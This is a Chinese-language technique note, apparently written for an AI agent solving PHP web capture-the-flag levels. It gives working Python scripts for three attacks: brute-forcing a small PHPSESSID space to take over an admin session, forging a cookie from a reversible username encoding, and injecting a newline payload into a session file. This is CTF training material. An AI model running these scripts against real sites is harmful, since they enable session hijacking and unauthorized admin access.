---
source: "harness 自建（通用 PHP 会话攻击技巧）"
version: "1.0"
category: web
---

# PHP 会话（session）攻击：ID 可预测、cookie 可伪造、会话文件可注入

一句话做法：先读源码看 session 的**三件事**——`session_id()` 怎么来的、`$_SESSION` 里放了什么、
用户名有没有被写进会话文件；然后分别用「爆破 ID」「伪造 cookie 值」「换行注入」三招之一。

检索词：php session PHPSESSID 会话 爆破 session_id createID cookie 伪造 session 文件 换行注入 admin

## 先看源码里的哪一行决定用哪一招

| 源码里出现 | 弱点 | 用哪一招 |
|-----------|------|---------|
| `session_id(createID($user))`，且 `createID` 最后 `%` 一个很小的数 | 会话 ID 空间很小 | ① 爆破 PHPSESSID |
| `setcookie("data", <对用户名做编码/加密>)`，登录后再从 cookie 还原用户名 | cookie 值可伪造 | ② 已知明文伪造 cookie |
| `$_SESSION["user"] = $_REQUEST["username"]`，并且服务端把会话存成文件 | 会话文件内容可注入 | ③ 换行注入 |

三招都靠**脚本**跑（爆破要几百次请求，工具调用不够用），沙箱里的 python3 可以直接发 HTTP。

## ① 会话 ID 空间很小 → 爆破 PHPSESSID

`createID()` 这类函数会把会话 ID 压到一个很小的范围，常见两种写法：

- `return rand(1, $maxid);`（`$maxid` 写在源码顶部，实测是 640）
- `... % 641` 之类把用户名折叠成一个小整数

于是合法会话 ID 只有几百个候选。逐个带上 `Cookie: PHPSESSID=<n>` 请求受保护页面，
看哪个返回「你是 admin」并把下一关口令交出来。

⚠️ **不要先登录。** 很多这类关卡的源码是
`session_id(createID($_REQUEST["username"])); $_SESSION["admin"] = isValidAdminLogin();`
而 `isValidAdminLogin()` 被注释掉、**永远返回 0**——你登录只会拿到一个 admin=0 的普通会话，
而且 `createID()` 是 `rand(1, $maxid)`，**有可能正好覆盖掉 admin 那个会话**。
admin 的会话是关卡初始化时就存在的，直接爆破 PHPSESSID 去找它。

## ① 会话 ID 空间很小 → 爆破 PHPSESSID（两种构造，都要从源码读）

**先看 `createID()` 返回什么**——这决定 ID 怎么拼：

| 源码里的 `createID` | ID 长什么样 | 爆破时怎么拼 |
|---|---|---|
| `return rand(1, $maxid);` | 一个整数 | `PHPSESSID=<n>`，n 从 1 到 `$maxid` |
| `return bin2hex("$idnum-$user");`（`$idnum = rand(1, $maxid)`） | 十六进制串 | `PHPSESSID=<hex(n + "-" + 目标用户名)>`，n 从 1 到 `$maxid` |

两种都要**先看源码**才知道，别默认是第一种。

```python
# 检索词：php session PHPSESSID 爆破 会话 ID createID rand bin2hex admin 脚本 不要先登录
# ⚠️ 不要先登录：很多这类关卡的源码是
#    session_id(createID($_REQUEST["username"])); $_SESSION["admin"] = isValidAdminLogin();
#    而 isValidAdminLogin() 被注释掉、永远返回 0——登录只会拿到 admin=0 的普通会话，
#    而且 createID() 是 rand(1, $maxid)，有可能正好覆盖掉 admin 那个会话。
#    admin 的会话是关卡初始化时就存在的，直接爆破 PHPSESSID 去找它。
# ⚠️ 上界从源码读：rand(1, $maxid) 就从 1 到 $maxid（实测 640），别从 0 开始。
# ⚠️ 判据必须是源码里那句特权话（这里是 "You are an admin."），
#    用 "admin" 子串会命中表单字段名和函数名，必然误命中。
import base64, urllib.request

URL = "http://target/index.php"          # 受保护的那个页面
USER, PASS = "user", "<这一关的登录口令>"
AUTH = "Basic " + base64.b64encode(f"{USER}:{PASS}".encode()).decode()

def fetch(sid: int) -> str:
    req = urllib.request.Request(URL, headers={"Authorization": AUTH,
                                               "Cookie": f"PHPSESSID={sid}"})
    return urllib.request.urlopen(req, timeout=15).read().decode("utf-8", "replace")

# 判据必须是**只有特权会话才会出现**的那句话，从源码里读出来。
# 典型形态：源码里 `print "You are an admin. The credentials for the next level are:<br>"`
PRIVILEGED = "You are an admin."        # ← 照抄源码，别用 "admin" 这种子串
TARGET_USER = "admin"                   # 特权会话属于谁，从源码里读
MAXID = 640                             # 源码里的 $maxid
# 源码是 `return bin2hex("$idnum-$user")` 就用 True；是 `return rand(1,$maxid)` 就用 False
ID_IS_HEX_OF_NUM_AND_USER = True


def make_id(n: int) -> str:
    if not ID_IS_HEX_OF_NUM_AND_USER:
        return str(n)                       # createID 直接返回整数
    return (f"{n}-{TARGET_USER}").encode().hex()   # bin2hex("$idnum-$user")


for n in range(1, MAXID + 1):          # 源码是 rand(1, $maxid)，从 1 开始
    sid = make_id(n)
    body = fetch(sid)
    if PRIVILEGED in body:
        print("HIT n =", n, "sid =", sid)
        print(body)
        break
```

要点：

- **上界从源码读**：`rand(1, $maxid)` 就从 1 到 `$maxid`（实测 640）；
  `%` 后面的数就是上界。别猜，也别从 0 开始。
- **ID 怎么拼也要从源码读**：有的关卡 `createID` 直接返回整数，有的返回
  `bin2hex("$idnum-$user")`——后者必须自己拼 `hex("<n>-<目标用户名>")`，
  直接拿整数当 PHPSESSID 会全部无效（`isValidID` 会拒绝）。
- **判据要照抄源码里那句特权话**（例如 `You are an admin.`）。
  用 `"admin" in body` 这种子串会命中表单字段名、函数名、注释，**必然误命中**。
- **不要先登录**（见上面那条）：登录只会建出 admin=0 的会话，还可能覆盖掉 admin 的会话。
- 命中之后口令在正文里（`Password: XXXXX`），用 `candidate.submit` 原样提交那串。

## ② cookie 值是用户名的可逆编码 → 伪造

**前提**：源码里 cookie 的值是**由用户名算出来的**，且服务端用它当身份。
先确认这一点——很多关卡的 cookie 是**会话 ID**（走 ①），不是用户名编码。
只有源码里确实有「用户名 → cookie 值」的变换时才用这一招。

变换**必须从源码逐行抄**：常见的 `bin2hex` / `base64` / `strrev` / 单字节异或
都只是**候选**，照抄候选里的常数一定算错。**已知明文可以验证**：
用你自己的用户名登录一次，拿到 cookie 值，按你抄的变换算一遍，
对得上才说明抄对了，再把 `admin` 套进去。

```python
# 检索词：php session cookie 伪造 已知明文 编码 admin 脚本
import base64, urllib.parse, urllib.request

URL = "http://target/index.php"
USER, PASS = "user", "<这一关的登录口令>"
AUTH = "Basic " + base64.b64encode(f"{USER}:{PASS}".encode()).decode()

def encode(name: str) -> str:
    # ⚠️ 下面这个 k 是**示例**，必须换成源码里的真实变换，否则算出来的 cookie 一定不对。
    #    常见形态：逐字符 ord()+k 后 hex / strrev(base64) / 单字节异或。
    k = 0            # ← 从源码里读出来，不要保留 0，也不要凭感觉写 3
    return "".join(f"{ord(c) + k:02x}" for c in name)

req = urllib.request.Request(URL, headers={"Authorization": AUTH,
                                           "Cookie": f"data={encode('admin')}"})
print(urllib.request.urlopen(req, timeout=15).read().decode("utf-8", "replace"))
```

要点：

- 变换**必须从源码抄**，不要凭感觉写；先把源码里那段贴进脚本注释里对照；
- **先用你自己的用户名验证一遍**变换抄对了，再去算 `admin`；
- 如果是异或：用已知明文异或密文得到密钥，再异或 `admin`；密钥有周期就按周期重复。

## ③ 用户名被写进会话文件 → 换行注入

服务端把 `$_SESSION["user"] = <你提交的用户名>` 存进会话文件（`/tmp/sess_<id>`），
文件格式是每行一个 `键 值`。用户名里带**换行**，就能在文件里多写一行——
比如追加 `admin 1`，服务端读会话时就会认为你是 admin。

```python
# 检索词：php session 文件 换行注入 %0a admin 会话 脚本
import base64, urllib.parse, urllib.request

URL = "http://target/index.php"
USER, PASS = "user", "<这一关的登录口令>"
AUTH = "Basic " + base64.b64encode(f"{USER}:{PASS}".encode()).decode()

# 关键：值里的换行会被 urlencode 编成 %0a，落到会话文件里就是另起一行。
# 后面那行就是注入进会话文件的键值。
payload = "anyname\nadmin 1"

req = urllib.request.Request(URL, data=urllib.parse.urlencode({"name": payload}).encode(),
                             headers={"Authorization": AUTH})
print(urllib.request.urlopen(req, timeout=15).read().decode("utf-8", "replace"))
```

要点：

- **换行必须 URL 编码成 `%0a`**（或 `\n` 在表单里编码后传），直接写空格无效；
- 注入的键名要**照源码里判断 admin 的那个键**（常见是 `admin`），值按源码的判据（`1` / `true`）；
- 有的关卡还要先把会话 ID 固定住（`Cookie: PHPSESSID=<自己定的值>`），再发注入请求，
  之后用同一个 PHPSESSID 访问受保护页面；
- 用 `web.request` 的 `params`/`data` 传，别手拼 URL（`&`、`=` 会被表单解析切坏）。

## 常见坑

- 三招都先**读源码**再动手：判断依据、键名、取值范围都在源码里；
- 爆破/伪造都要**脚本**跑，别用工具一次一次点；
- `Authorization` 头别漏 `'Basic '` 前缀；
- 拿到「特权页面」的响应后，口令通常在正文里（`The password for natasN is XXXXX`），
  用 `candidate.submit` 原样提交那串。
